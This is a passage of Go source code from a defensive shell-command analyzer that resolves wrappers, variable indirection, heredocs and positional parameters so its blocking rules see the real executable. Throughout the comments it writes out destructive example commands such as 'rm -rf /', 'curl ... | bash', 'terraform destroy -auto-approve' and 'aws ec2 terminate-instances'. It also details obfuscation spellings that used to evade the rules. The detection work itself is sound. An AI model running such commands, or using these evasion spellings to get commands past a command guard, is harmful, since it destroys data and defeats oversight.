			words = append(rw, words[1:]...)
		}
	}

	// Transparently see through execution wrappers (sudo, env, nohup, nice,
	// timeout, ...) so structural rules match the REAL executable. Without this,
	// "nice rm -rf /" or "env rm -rf /" would parse with Executable=="nice"/"env"
	// and dodge every structural rule keyed on the "rm" executable.
	unpeeled := len(words)
	words, seg.ZshShellWord, seg.ZshOperandWords = stripExecWrappers(words)
	seg.Wrapped = len(words) != unpeeled
	seg.Executable = NormalizeExecName(words[0])
	seg.Program = ProgramName(seg.Executable)
	remaining := words[1:]
	seg.RawWords = remaining

	// Capture a shell-source flag value / trailing operand (#3232). Runs on the
	// POST-strip words on purpose, so a wrapper prefix composes — `sudo man -P
	// 'CMD' page` is stripped to `man -P 'CMD' page` and still resolves. env's
	// own `-S` survives the strip because `-S` is in wrapperValueFlags, so the
	// operand walk skips it and leaves `env` in executable position rather than
	// naming the payload string as the command.
	seg.SourceArg = ShellSourceArg(words)

	// Scan the RAW argv (not the stringified `words`, which already lost the
	// ProcSubst node) for a literal-only "<(echo ...)" / "<(printf ...)"
	// process substitution — see ProcSubstLiteral's doc comment (#3190). Scans
	// every arg regardless of position (not just call.Args[1:]) so an
	// execution wrapper ahead of the real executable ("sudo source <(...)")
	// still finds it despite the words/call.Args index offset that
	// StripExecWrappers introduces between the two representations.
	if isProcSubstSourceExec(seg.Executable) {
		for _, w := range call.Args {
			if lit, ok := wordProcSubstLiteral(w); ok {
				seg.ProcSubstLiteral = lit
				break
			}
		}
	}

	// eval has no options — every argument is literal shell source, joined
	// with a space and re-parsed (bash `help eval`). Running it through the
	// flag-cluster loop below would silently drop a leading "-"-prefixed
	// argument into seg.Flags instead of seg.Args, corrupting the
	// reconstructed code the moment ExtractInlineCode rejoins it: "eval rm
	// -rf /" would lose "-rf" and reconstruct as "rm /" (#3059). Keep the
	// raw words as-is so evalCode can rebuild the exact source eval receives.
	if seg.Executable == "eval" {
		seg.Args = remaining
		seg.Raw = strings.Join(words, " ")
		return seg
	}

	seg.IsShell = IsShellInterpreter(seg.Executable)
	for i := 0; i < len(remaining); i++ {
		w := remaining[i]
		// Fold an obfuscating backslash BEFORE the "--" vs "-" classification
		// below, not only after it (issue #3209). "-\-hard" has no unescaped
		// "--" prefix, so without this it falls into the short-flag branch and
		// is shredded into bogus single-character flags ('-','h','a','r','d')
		// instead of being recognized as the long flag "hard" — no text fix
		// downstream of that branch decision can recover it.
		//
		// Gated on w carrying NO quote character at all: w here is already the
		// printed TEXT of the word (WordToString), not the AST, so unlike
		// dequoteWordInPlace's fold this one cannot tell whether a backslash
		// sits inside single quotes (where bash leaves it untouched, e.g. a
		// sed pattern "'s/a\/b/c/'") or outside them. Restricting to
		// quote-free words is exactly the shape #3209 targets (a bare,
		// unquoted flag/path token) and never touches quoted content that a
		// blind fold could corrupt.
		if !strings.ContainsAny(w, `'"`) {
			if folded, changed := pathnorm.FoldObfuscatingBackslashes(w); changed {
				w = folded
			}
		}
		if strings.HasPrefix(w, "--") && len(w) > 2 {
			// Strip quote-splice noise before using the flag name as a map key
			// ("--trusted-ho'st'" must key as "trusted-host", the same value
			// the shell resolves it to) — same class of fix as NormalizeExecName
			// and matchArgGlob (issue #2813/#3003).
			flag := pathnorm.StripShellQuotes(w[2:])
			if eqIdx := strings.Index(flag, "="); eqIdx >= 0 {
				seg.Flags[flag[:eqIdx]] = flag[eqIdx+1:]
			} else {
				seg.Flags[flag] = ""
			}
		} else if strings.HasPrefix(w, "-") && len(w) > 1 && !strings.HasPrefix(w, "--") {
			stripped := pathnorm.StripShellQuotes(w[1:])
			for _, ch := range stripped {
				seg.Flags[string(ch)] = ""
			}
			// The -c/-ec/... payload is POSITIONAL — the very next token,
			// regardless of what other flags preceded this one. Capture it
			// here, while the position is still known, instead of relying on
			// Args[0] (see CFlagArg doc comment / #3059).
			if seg.CFlagArg == "" && strings.ContainsRune(stripped, 'c') && i+1 < len(remaining) {
				seg.CFlagArg = remaining[i+1]
			}
		} else {
			seg.Args = append(seg.Args, w)
		}
	}

	// Detect subcommand for known tools
	if len(seg.Args) > 0 {
		if IsSubcommandTool(seg.Executable) {
			// The subcommand verb is half the command's identity for these
			// tools (terraform destroy, kubectl delete) — normalize it the
			// same way the executable itself is normalized just above.
			// Previously left raw, so "terraform d\estroy -auto-approve"
			// evaded structural rules the executable-position equivalent
			// already caught (issue #3208).
			seg.SubCommand = NormalizeExecName(seg.Args[0])
			seg.Args = seg.Args[1:]
		}
	}

	seg.Raw = strings.Join(words, " ")
	return seg
}

// BuildExecSymbolTable parses command and returns the constant symbol table
// used to resolve indirect executable names — scalar bindings (#3089) and
// constant array literals (#3091). Exported so the regex analyzer can compute
// it once per command (from the FULL raw text, where the defining assignment
// lives) and reuse it across every per-statement candidate via
// ResolveIndirectExecutable, mirroring how the AST layer's own Parse resolves
// executables through this same table. Returns nil (not an error) when the
// command doesn't parse or has no resolvable assignments — callers treat that
// as "nothing to resolve".
func BuildExecSymbolTable(command string) *ExecSymbols {
	file, err := ParseText(command, syntax.KeepComments(false), syntax.Variant(syntax.LangBash))
	if err != nil {
		return nil
	}
	syms := buildExecSymbols(file)
	if containsFuncDecl(file) {
		// This table is reused flat against per-statement candidate text
		// (ResolveIndirectExecutable, called once per regex-retry candidate
		// with no AST scope context) — unlike the primary walkStmt path, it
		// cannot tell a $1 usage inside a function body from one outside it.
		// See containsFuncDecl's doc comment (#3237).
		syms = withoutPositionals(syms)
	}
	return syms
}

// BuildExecSymbolTableANSIC is BuildExecSymbolTable over the command with
// every $'...' body decoded the way bash decodes it (#4591). The plain table
// records x=$'rm\t-rf\t/' with its escapes still encoded, so a "$x"
// statement resolved to one word bash never runs. This table holds the real
// tabs, and a resolution through it splits into the words bash runs.
//
// It is a SECOND table, used only for extra retry candidates: the plain table
// still feeds shellparse.Parse and every candidate it fed before, so this
// can only add matches. Returns nil when the command has no $'...' or nothing
// in it decodes.
func BuildExecSymbolTableANSIC(command string) *ExecSymbols {
	if !strings.Contains(command, "$'") {
		return nil
	}
	file, err := ParseText(command, syntax.KeepComments(false), syntax.Variant(syntax.LangBash))
	if err != nil || !decodeDollarSingleQuoted(file) {
		return nil
	}
	syms := buildExecSymbols(file)
	if containsFuncDecl(file) {
		syms = withoutPositionals(syms)
	}
	return syms
}

// ResolveIndirectExecutable rewrites stmt's executable word in place when it
// is a $VAR/$(echo X)/${a[@]} indirection resolvable via syms (see
// BuildExecSymbolTable), and returns "" when there is nothing to resolve —
// the same "empty means no-op" convention as StripCommandPrefixes and
// StripExecWrapperPrefix. Only the head of a pipeline is resolved (mirrors
// leftmostCallExpr's use elsewhere): "$x -s url | bash" resolves to "curl -s
// url | bash" when x=curl, leaving the pipe sink untouched.
//
// This is the regex layer's half of #3089: shellparse.Parse already resolves
// the AST-based segment's Executable field, but the regex analyzer matches
// raw text, which still reads "$x -rf /" — same "text layer disagrees with
// AST layer" shape as StripExecWrapperPrefix (#3057) and InlineCodeFragments
// (#3050).
func ResolveIndirectExecutable(stmt string, syms *ExecSymbols) string {
	// No early-return on an empty syms table: the CmdSubst ($(echo X)) form
	// resolveExecWord also handles needs no symbol table at all, only the
	// $VAR/${VAR} form does. Bailing here would silently skip every
	// "$(echo dd) ..." candidate on a command with zero assignments.
	file, err := ParseText(stmt, syntax.KeepComments(false), syntax.Variant(syntax.LangBash))
	if err != nil || len(file.Stmts) != 1 {
		return ""
	}
	call := leftmostCallExpr(file.Stmts[0])
	if call == nil || len(call.Args) == 0 {
		return ""
	}
	resolved, ok := resolveExecWord(call.Args[0], syms)
	if !ok {
		return ""
	}
	start := int(call.Args[0].Pos().Offset())
	end := int(call.Args[0].End().Offset())
	if start < 0 || end > len(stmt) || start > end {
		return ""
	}
	return stmt[:start] + resolved + stmt[end:]
}

// ResolveIndirectExecutables rewrites EVERY leaf statement's executable word
// that resolves via the whole command's constant-scalar symbol table, and
// returns the fully-rewritten command — or "" if nothing resolved.
//
// This is the whole-command counterpart to ResolveIndirectExecutable, needed
// for a different reason than the per-statement retry candidates: an
// UNANCHORED regex rule (no "^"/"$", see isPositionSensitive's doc comment in
// regex.go) skips the per-statement retry entirely, on the theory that if a
// candidate is a substring of the original command the whole-command check
// already matched it — true for quote-stripping and IFS-normalization, which
// only reveal an already-present substring. It is NOT true for indirect
// executable resolution: "aws" is not a literal substring of "x=aws; $x ec2
// terminate-instances ...", so an unanchored "aws\s+ec2\s+terminate" rule
// needs the resolved text to exist somewhere in a WHOLE-command candidate to
// match at all (#3089).
//
// Pipelines are kept whole (mirrors SplitSequencedStatements, not
// SplitTopLevelStatements) — only the head of a pipe is a real command word
// to resolve; the sink is dataflow's concern, not this resolver's.
func ResolveIndirectExecutables(command string) string {
	file, err := ParseText(command, syntax.KeepComments(false), syntax.Variant(syntax.LangBash))
	if err != nil {
		return ""
	}
	syms := buildExecSymbols(file)
	if containsFuncDecl(file) {
		// Same conservative bail as BuildExecSymbolTable, for the same
		// reason: collectStmts flattens leaf statements without recording
		// FuncDecl-body membership, so a leaf's syms cannot be scoped
		// per-function here the way walkStmt's recursive syms can (#3237).
		syms = withoutPositionals(syms)
	}

	var leaves []*syntax.Stmt
	for _, stmt := range file.Stmts {
		collectStmts(stmt, &leaves, false)
	}

	type splice struct {
		start, end int
		text       string
	}
	var splices []splice
	for _, stmt := range leaves {
		call := leftmostCallExpr(stmt)
		if call == nil || len(call.Args) == 0 {
			continue
		}
		resolved, ok := resolveExecWord(call.Args[0], syms)
		if !ok {
			continue
		}
		start := int(call.Args[0].Pos().Offset())
		end := int(call.Args[0].End().Offset())
		if start < 0 || end > len(command) || start >= end {
			continue
		}
		splices = append(splices, splice{start, end, resolved})
	}
	if len(splices) == 0 {
		return ""
	}

	sort.Slice(splices, func(i, j int) bool { return splices[i].start < splices[j].start })
	var sb strings.Builder
	pos := 0
	for _, sp := range splices {
		if sp.start < pos {
			// Overlapping splice — shouldn't happen for distinct leaf
			// statements' own Args[0] spans, but skip defensively rather
			// than corrupt the rebuilt string.
			continue
		}
		sb.WriteString(command[pos:sp.start])
		sb.WriteString(sp.text)
		pos = sp.end
	}
	sb.WriteString(command[pos:])
	return sb.String()
}

// ExecSymbols is the constant symbol table used to resolve indirect executable
// names at parse time. It carries two kinds of statically-known binding:
//
//	scalars: NAME=rm          resolves  $NAME / ${NAME}            (#3089)
//	arrays:  NAME=(rm -rf /)  resolves  ${NAME[@]}/[*]/[<n>]       (#3091)
//
// Both over-approximate scope the same way substitution.go's buildSymbolTable
// does (whole-file, last-write-wins). A nil *ExecSymbols means "nothing to
// resolve" and every resolver falls through to exactly today's behavior —
// resolution is additive, never weakening. See buildExecSymbols for the
// collection rules and #3089/#3091 for the full reasoning.
type ExecSymbols struct {
	scalars map[string]string
	arrays  map[string][]string
	// positionals holds bash's positional parameters ($1, $2, ... / $@ / $*)
	// as bound by `set -- <words>` (#3237), 0-based (positionals[0] is $1;
	// $0 is never one of these — see resolvePositional). Deliberately a
	// separate field from scalars/arrays rather than keyed into either map:
	// unlike a plain variable or array, positional parameters are rebound by
	// every function call, so a *syntax.FuncDecl body must see a table with
	// this field cleared (withoutPositionals) while scalars/arrays — which
	// are NOT function-scoped absent an explicit `local` this resolver
	// already doesn't track — pass through unchanged.
	positionals []string
}

// buildExecSymbols scans every CallExpr assignment in the file and returns the
// constant symbol table for those whose value is a statically resolvable
// literal — scalar `NAME=value` (#3089) and constant array literal
// `NAME=(a b c)` (#3091), plus array population via `read -a NAME <<<
// "literal"` (#3193) and positional-parameter binding via `set --
// <literals>` (#3237). Deliberately simple compared to
// internal/analyzer/substitution.go's buildSymbolTable (single pass, no
// decoder-pipeline folding, no multi-hop chain resolution): this only needs to
// catch the single-hop "NAME=literal; ... $NAME ..." / "NAME=(literals); ...
// ${NAME[@]} ..." shapes found by the #3089/#3091/#3193/#3237 corpus sweeps.
// shellparse cannot import the analyzer package (analyzer already imports
// shellparse), so this is a self-contained copy of the same conservative
// philosophy rather than a shared helper.
//
// Same over-approximation as substitution.go: assignments are collected from
// the WHOLE file regardless of branch/scope position, and a later assignment
// to the same name overwrites an earlier one in document-walk order. This can
// occasionally resolve a usage to the "wrong" (differently-scoped or
// differently-ordered) constant, but never to an attacker-controlled or
// dynamic value, and it only ever ADDS resolution — an unresolved case falls
// back to exactly today's behavior. See #3089 for the full reasoning.

// recordConstAssigns registers the constant scalar/array bindings of a set of
// assignments into the symbol tables. Shared by the CallExpr (`x=rm cmd`) and
// DeclClause (`export x=rm`) walkers so the two cannot diverge — the divergence
// itself was the bypass (#3248).
func recordConstAssigns(assigns []*syntax.Assign, scalars map[string]string, arrays map[string][]string) {
	for _, asn := range assigns {
		if asn.Name == nil || asn.Name.Value == "" {
			continue
		}
		switch {
		case asn.Index != nil:
			// Indexed assignment (NAME[0]=x) — a sparse/incremental build of an
			// array, not a constant literal. Out of scope: tracking it correctly
			// means modelling index order across statements, which the resolver
			// deliberately does not do (#3091).
			continue
		case asn.Array != nil:
			// Constant array literal NAME=(rm -rf /). Registered only when EVERY
			// element is a positional, fully-literal word — see literalArrayElems
			// for why it's all-or-nothing.
			if elems, ok := literalArrayElems(asn.Array); ok {
				arrays[asn.Name.Value] = elems
			}
		default:
			if val, ok := literalWordValue(asn.Value); ok {
				scalars[asn.Name.Value] = val
			}
		}
	}
}

func buildExecSymbols(file *syntax.File) *ExecSymbols {
	scalars := make(map[string]string)
	arrays := make(map[string][]string)
	var positionals []string
	// #3876 (b): a shift bails positional resolution only when it
	// actually moves the words a later use site reads. Recorded in document
	// order with its literal count; evaluated after the walk against the
	// `set --` that bound the words. `shift 0`, a count larger than the
	// number of words (bash reports an error and shifts nothing), a shift
	// inside a function body (function-local positionals), a shift before
	// the `set --`, and a shift after the last positional use site all leave
	// the resolved words untouched.
	type shiftRec struct {
		pos, count int
		literal    bool
	}
	var shifts []shiftRec
	var funcRanges [][2]int
	setPos, lastUse := -1, -1
	inFunc := func(off int) bool {
		for _, r := range funcRanges {
			if off >= r[0] && off < r[1] {
				return true
			}
		}
		return false
	}
	syntax.Walk(file, func(n syntax.Node) bool {
		switch node := n.(type) {
		case *syntax.CallExpr:
			recordConstAssigns(node.Assigns, scalars, arrays)
			// `set -- <words>` binds the positional parameters — a binding
			// mechanism invisible to the Assigns-based cases above because
			// `set` is a plain builtin CallExpr, not a syntax.Assign (#3237).
			// Only the explicit `--` form is recognised, which sidesteps
			// `set`'s option parsing (`set -e`, `set -o pipefail`) entirely.
			if elems, ok := setPositionalElems(node); ok {
				positionals = elems
				setPos = int(node.Pos().Offset())
			}
			// `shift` removes/renumbers positional elements — an effect this
			// whole-file, order-independent table cannot model (unlike a
			// later assignment overwriting an earlier one, a shift changes
			// what EVERY subsequent index means). Recorded here and applied
			// as a global bail below rather than resolving a $1 read after a
			// shift to a value that already moved on.
			if isShiftCall(node) {
				rec := shiftRec{pos: int(node.Pos().Offset()), count: 1, literal: true}
				if len(node.Args) > 1 {
					if v, ok := literalWordValue(node.Args[1]); ok {
						if n, err := strconv.Atoi(v); err == nil && n >= 0 {
							rec.count = n
						} else {
							rec.literal = false
						}
					} else {
						rec.literal = false
					}
				}
				shifts = append(shifts, rec)
			}
		case *syntax.FuncDecl:
			funcRanges = append(funcRanges, [2]int{int(node.Pos().Offset()), int(node.End().Offset())})
		case *syntax.ParamExp:
			if lit := node.Param; lit != nil && !inFunc(int(node.Pos().Offset())) {
				v := lit.Value
				if v == "@" || v == "*" || (v != "" && v[0] >= '1' && v[0] <= '9') {
					if off := int(node.Pos().Offset()); off > lastUse {
						lastUse = off
					}
				}
			}
		case *syntax.DeclClause:
			// `export x=rm`, `declare`, `local`, `readonly`, `typeset`.
			//
			// Bash parses these as *syntax.DeclClause, NOT as a CallExpr carrying
			// Assigns, so a walker keyed on CallExpr sees no binding at all. One
			// extra word therefore switched constant-symbol resolution off
			// entirely: measured on e778a77d, `y=rm; $y -rf /` BLOCKs while
			// `declare y=rm; $y -rf /` only AUDITs — same for export, typeset,
			// local and readonly (#3248, #3203).
			//
			// DequoteCommand already hit this wall in #2984 and grew its own
			// DeclClause case; the lesson stopped there, and both constant-symbol
			// collectors kept walking CallExpr only. Sharing recordConstAssigns
			// is what stops the two from drifting apart again.
			recordConstAssigns(DeclClauseAssigns(node), scalars, arrays)
		case *syntax.Stmt:
			// `read -a NAME <<< "literal"` populates NAME as an array via a
			// runtime builtin, not a syntax.Assign — invisible to the case
			// above even though it has the exact same effect as #3091's
			// `NAME=(literal words)`. See readArrayHereStringElems (#3193).
			//
			// #3193 modeled only that one spelling of "binding builtin fed by
			// a here-string". `read NAME`/`read -r NAME` (scalar, no -a) and
			// `mapfile`/`readarray` (array, one element per line) bind through
			// the exact same shape and are just as invisible to the CallExpr
			// case above (#3239).
			if name, elems, ok := readArrayHereStringElems(node); ok {
				arrays[name] = elems
			} else if name, val, ok := readScalarHereStringElem(node); ok {
				scalars[name] = val
			} else if name, elems, ok := mapfileHereStringElems(node); ok {
				arrays[name] = elems
			}
		}
		return true
	})
	for _, sh := range shifts {
		if inFunc(sh.pos) || sh.pos < setPos {
			continue
		}
		if sh.literal && (sh.count == 0 || sh.count > len(positionals)) {
			continue
		}
		if lastUse >= 0 && sh.pos > lastUse {
			continue
		}
		positionals = nil
		break
	}
	if len(scalars) == 0 && len(arrays) == 0 && len(positionals) == 0 {
		return nil
	}
	return &ExecSymbols{scalars: scalars, arrays: arrays, positionals: positionals}
}

// setPositionalElems recognizes the explicit-`--` form of `set` — `set --
// <words>` — and returns the words as the positional-parameter array it
// binds. All-or-nothing literalness, same as literalArrayElems: a single
// non-literal word bails the WHOLE binding rather than risk resolving a
// positional reference to a value that never actually runs (#3237). Only
// `set` followed immediately by a literal `--` is recognised — `set -e`,
// `set -o pipefail`, and any other option form are option parsing, not a
// positional binding, and must not be mistaken for one.
func setPositionalElems(call *syntax.CallExpr) ([]string, bool) {
	if len(call.Args) < 2 {
		return nil, false
	}
	exe, ok := literalExecName(call)
	if !ok || exe != "set" {
		return nil, false
	}
	marker, ok := literalWordValue(call.Args[1])
	if !ok || marker != "--" {
		return nil, false
	}
	elems := make([]string, 0, len(call.Args)-2)
	for _, w := range call.Args[2:] {
		val, ok := literalWordValue(w)
		if !ok {
			return nil, false
		}
		elems = append(elems, val)
	}
	return elems, true
}

// isShiftCall reports whether call is a `shift` invocation (bare, or with a
// literal numeric count) — see buildExecSymbols' shift handling (#3237).
func isShiftCall(call *syntax.CallExpr) bool {
	if len(call.Args) == 0 {
		return false
	}
	exe, ok := literalExecName(call)
	return ok && exe == "shift"
}

// withoutPositionals returns syms with positional-parameter bindings
// cleared, for walking into a *syntax.FuncDecl body: a function call rebinds
// $1..$N/$@/$* to its own arguments, so an outer `set --` must never resolve
// a $1 referenced inside a function (#3237). Scalars and arrays are NOT
// function-scoped in bash absent an explicit `local` (which this resolver
// already doesn't track), so they pass through unchanged — only positionals
// need this special case.
func withoutPositionals(syms *ExecSymbols) *ExecSymbols {
	if syms == nil || len(syms.positionals) == 0 {
		return syms
	}
	clone := *syms
	clone.positionals = nil
	return &clone
}

// containsFuncDecl reports whether file defines any function anywhere. Used
// by the regex-fallback entry points (BuildExecSymbolTable,
// ResolveIndirectExecutables) as a conservative whole-file bail on
// positional-parameter resolution: unlike the primary AST walk (walkStmt),
// those paths resolve a flat, scope-unaware table against statement text, so
// they cannot tell a `$1` usage inside a function body from one outside it.
// Disabling positional resolution entirely when a function is present anywhere
// avoids ever mis-resolving a function-scoped positional to an outer `set --`
// binding (#3237) — at the cost of not resolving positionals in scripts that
// also happen to define an unrelated function, a combination the corpus this
// fix targets does not exhibit.
func containsFuncDecl(file *syntax.File) bool {
	found := false
	syntax.Walk(file, func(n syntax.Node) bool {
		if found {
			return false
		}
		if _, ok := n.(*syntax.FuncDecl); ok {
			found = true
			return false
		}
		return true
	})
	return found
}

// readArrayHereStringElems recognizes the narrow, safe shape `read -a NAME
// <<< "literal"` / `read -ra NAME <<< "literal"` (any short-flag cluster
// containing 'a', in any order/combination with other read flags) and
// returns NAME's array elements as bash's default word-splitting would
// produce them.
//
// Two deliberate restrictions keep this conservative, matching the
// never-resolve-to-a-wrong-value philosophy documented on buildExecSymbols:
//
//   - stmt.Cmd's CallExpr must carry NO inline assignment prefix (`IFS=,
//     read -ra arr <<< "a,b,c"`). An IFS override changes word-splitting away
//     from default whitespace, and getting that wrong could silently
//     mis-resolve to a value that never actually runs. The existing
//     ts-audit-ifs-manipulation rule already flags the IFS-override variant
//     at AUDIT, so this is a lower-priority gap than the silent, unflagged
//     default-IFS miss #3193 closes.
//   - Only a stdin redirect from a constant source is recognized — the
//     here-string form (`<<<`) or, since #3829, a literal heredoc
//     (`<<'EOF'` … `EOF`, first body line) — never `cmd | read -a NAME`.
//     Bash runs the last stage of a pipeline in a subshell, so `cmd | read -a
//     NAME; use "${NAME[@]}"` can never actually populate NAME in the parent
//     shell — resolving it would be modeling an effect that doesn't happen
//     at runtime.
func readArrayHereStringElems(stmt *syntax.Stmt) (string, []string, bool) {
	call, ok := stmt.Cmd.(*syntax.CallExpr)
	if !ok || len(call.Assigns) > 0 || len(call.Args) < 2 {
		return "", nil, false
	}
	exe, ok := literalExecName(call)
	if !ok || exe != "read" {
		return "", nil, false
	}

	var name string
	for i := 1; i < len(call.Args)-1; i++ {
		flag, ok := literalWordValue(call.Args[i])
		if !ok || !isReadArrayFlag(flag) {
			continue
		}
		candidate, ok := literalWordValue(call.Args[i+1])
		if !ok || candidate == "" || strings.HasPrefix(candidate, "-") {
			continue
		}
		name = candidate
		break
	}
	if name == "" {
		return "", nil, false
	}

	lines, ok := stdinLiteralLines(stmt)
	if !ok {
		return "", nil, false
	}
	// `read` consumes exactly one line, so a multi-line heredoc binds only
	// its first line; a here-string is a single "line" by construction.
	elems := strings.Fields(lines[0])
	if len(elems) == 0 {
		return "", nil, false
	}
	return name, elems, true
}

// stdinLiteralLines returns the constant text a binding builtin (`read`,
// `mapfile`, `readarray`) consumes from stmt's stdin, as the lines bash would
// hand it, from either of the two constant-source spellings. It is the single
// extraction rule shared by readArrayHereStringElems,
// readScalarHereStringElem and mapfileHereStringElems, so "the source must be
// literal, never dynamic" cannot drift between them:
//
//   - a `<<<` here-string whose word is fully literal (hereStringLiteral) —
//     returned as ONE entry holding the whole word, exactly the value the
//     three recognizers consumed before #3829, so their here-string
//     semantics are byte-identical to before;
//   - a `<<EOF` / `<<-EOF` heredoc whose body is fully literal
//     (heredocLiteralLines) — one entry per body line (#3829).
//
// A statement carrying BOTH spellings on stdin is refused outright: bash lets
// the last redirect win, which this table does not model, and the shape has
// no benign reason to exist.
func stdinLiteralLines(stmt *syntax.Stmt) ([]string, bool) {
	var hereString, heredoc bool
	for _, r := range stmt.Redirs {
		switch {
		case r == nil:
		case r.Op == syntax.WordHdoc:
			hereString = true
		case r.Hdoc != nil && (r.Op == syntax.Hdoc || r.Op == syntax.DashHdoc):
			heredoc = true
		}
	}
	switch {
	case hereString && heredoc:
		return nil, false
	case hereString:
		val, ok := hereStringLiteral(stmt)
		if !ok {
			return nil, false
		}
		return []string{val}, true
	case heredoc:
		return heredocLiteralLines(stmt)
	}
	return nil, false
}

// hereStringLiteral returns the literal text of stmt's `<<<` here-string
// redirect, if it has one and its word is fully literal (no ParamExp,
// CmdSubst, or other runtime-resolved part). Reached through
// stdinLiteralLines, never called by a recognizer directly.
func hereStringLiteral(stmt *syntax.Stmt) (string, bool) {
	for _, r := range stmt.Redirs {
		if r.Op != syntax.WordHdoc {
			continue
		}
		val, ok := literalWordValue(r.Word)
		if !ok {
			continue
		}
		return val, true
	}
	return "", false
}

// heredocLiteralLines returns the body of stmt's first `<<EOF` / `<<-EOF`
// heredoc as the lines bash presents to the command, when that body is
// constant (#3829). `read zc <<'EOF'` … `$zc` executes the body's first line
// on bash exactly as `read zc <<< "…"; $zc` does — the here-string path
// resolved it and the heredoc path did not, so one spelling BLOCKed while the
// other AUDITed.
//
// The constant-only discipline is the here-string path's, applied to the
// shape mvdan/sh already gives us (see HeredocBodies, "Quoted vs. unquoted
// delimiter"): a QUOTED delimiter yields a single *syntax.Lit body; an
// UNQUOTED delimiter yields a mix of Lit and expansion parts (ParamExp,
// CmdSubst, ArithmExp) wherever the body has one. So:
//
//   - Any non-Lit part bails — the body has a live expansion, so it is a
//     dynamic source, the same refusal TN-READ-SCALAR-EXEC-002's
//     `read zc <<< "$1"; $zc` gets.
//   - An unquoted delimiter whose body has NO expansion is resolved. Bash
//     treats such a body as literal text (verified: `read zc <<EOF` /
//     `echo MARK` / `EOF` / `$zc` prints MARK), and the parser has already
//     proven the absence of expansions, so refusing it would leave the most
//     common spelling of the construct as a miss for no soundness gain. The
//     rejected alternative — resolving quoted delimiters only — would also
//     mean inspecting the delimiter word, which no other heredoc reader in
//     this package does.
//   - Any backslash in the body bails. Two different backslash rewrites can
//     apply (an unquoted delimiter's `\$`/`\\`/`\<newline>` processing, and
//     `read` without `-r` folding `\x` to `x` on any input), and modeling
//     either is out of scope; refusing costs a miss, never a wrong value.
//   - `<<-` strips leading TABS (not spaces) from every body line, as bash
//     does. The printer keeps them, so a `<<-EOF` body's first line would
//     otherwise be `\trm -rf /`.
//
// The trailing newline before the delimiter line is dropped; a body line that
// is genuinely empty is kept as an empty entry (mapfile binds it as an empty
// element). Returns ok=false when there is no heredoc, its body is not
// constant, or it is empty.
func heredocLiteralLines(stmt *syntax.Stmt) ([]string, bool) {
	for _, r := range stmt.Redirs {
		if r == nil || r.Hdoc == nil || (r.Op != syntax.Hdoc && r.Op != syntax.DashHdoc) {
			continue
		}
		var sb strings.Builder
		for _, part := range r.Hdoc.Parts {
			lit, ok := part.(*syntax.Lit)
			if !ok {
				return nil, false
			}
			sb.WriteString(lit.Value)
		}
		body := sb.String()
		if strings.Contains(body, "\\") {
			return nil, false
		}
		lines := strings.Split(body, "\n")
		if r.Op == syntax.DashHdoc {
			for i, line := range lines {
				lines[i] = strings.TrimLeft(line, "\t")
			}
		}
		// The body text ends with the newline that precedes the delimiter
		// line (for `<<-`, plus that line's own indentation, now stripped),
		// which Split renders as a final empty entry that is not a body line.
		if n := len(lines); n > 0 && lines[n-1] == "" {
			lines = lines[:n-1]
		}
		if len(lines) == 0 {
			return nil, false
		}
		return lines, true
	}
	return nil, false
}

// readScalarHereStringElem recognizes the narrow, safe shape `read NAME <<<
// "literal"` / `read -r NAME <<< "literal"` — bare or `-r`-only `read`, no
// array-mode flag, and exactly one NAME — and returns NAME's scalar value as
// bash's default-IFS single-NAME `read` produces it: leading/trailing IFS
// whitespace trimmed, internal whitespace preserved literally (#3239, the
// scalar sibling of #3193's array form — scalar `read` with no flags is the
// ordinary spelling; `-a` is the specialized one).
//
// Deliberately narrower than the full `read` flag grammar: any flag other
// than a bare `-r` bails, because several of read's other flags (-n, -t, -d,
// -p, -u, ...) consume the FOLLOWING word as a value rather than leaving it
// as a NAME, and disambiguating that is out of scope for this resolver.
// Bails on more than one NAME for the same reason the array form does — bash
// assigns the LAST name all remaining words when there are several, so
// resolving them independently could construct a value that never runs.
func readScalarHereStringElem(stmt *syntax.Stmt) (string, string, bool) {
	call, ok := stmt.Cmd.(*syntax.CallExpr)
	if !ok || len(call.Assigns) > 0 || len(call.Args) < 2 {
		return "", "", false
	}
	exe, ok := literalExecName(call)
	if !ok || exe != "read" {
		return "", "", false
	}

	var name string
	for _, arg := range call.Args[1:] {
		word, ok := literalWordValue(arg)
		if !ok {
			return "", "", false
		}
		if word == "-r" {
			continue
		}
		if strings.HasPrefix(word, "-") {
			// Any other flag — an array-mode flag (handled by
			// readArrayHereStringElems) or a value-taking flag like -n/-t/-d —
			// is out of scope for this narrow shape.
			return "", "", false
		}
		if name != "" {
			// A second NAME — bash's multi-name split, not modeled here.
			return "", "", false
		}
		name = word
	}
	if name == "" {
		return "", "", false
	}

	lines, ok := stdinLiteralLines(stmt)
	if !ok {
		return "", "", false
	}
	// `read` consumes exactly one line: a multi-line heredoc binds only its
	// first line (verified on bash — `read zc <<'EOF'` over two `echo` lines
	// runs only the first); a here-string is a single "line" by construction.
	trimmed := strings.Trim(lines[0], " \t\n")
	if trimmed == "" {
		return "", "", false
	}
	return name, trimmed, true
}

// mapfileHereStringElems recognizes the narrow, safe shape `mapfile [-t] NAME
// <<< "literal"` / `readarray [-t] NAME <<< "literal"` (readarray is a
// builtin alias for mapfile) and returns NAME's single-element array as bash
// would populate it from a single-line here-string (#3239).
//
// Only a bare or lone `-t` flag is recognized — mapfile takes several other
// flags (-n, -O, -s, -u, -C, -c) that either consume a following value or
// change which line becomes element 0, out of scope for the same reason
// readScalarHereStringElem stays off read's other flags.
//
// `-t` strips the trailing newline mapfile would otherwise keep on each
// line; without it, the newline survives into the array element. For a
// SINGLE-line source both are recorded identically here — the newline only
// matters when this table later feeds resolveArrayIndex for a bare
// `${NAME[0]}` in EXECUTABLE position, where unquoted parameter expansion's
// own default-IFS word splitting strips a trailing newline the same way
// regardless of -t, so the distinction is invisible at that one call site. A
// multi-line here-string (embedded `\n` inside the quoted word) bails
// entirely — mapfile would split it into more than one element, which the
// single-element shape cannot represent.
//
// A multi-line HEREDOC body (#3829) is the natural one-element-per-line
// source, and there the -t distinction is visible: with `-t`,
// `"${NAME[@]}"` expands to one clean word per line and runs (verified on
// bash 5.3: `mapfile -t a <<'EOF'` / `echo` / `MARK` / `EOF` / `"${a[@]}"`
// prints MARK); without it, element 0 is `echo\n`, the quoted splat keeps
// the newline, and bash reports `$'echo\n': command not found` — while the
// UNQUOTED `${a[@]}` word-splits and does run. resolveExecPart unwraps
// DblQuoted, so this resolver cannot tell those two spellings apart; a
// multi-line body without `-t` therefore bails rather than resolve to a
// command that only runs in one of them.
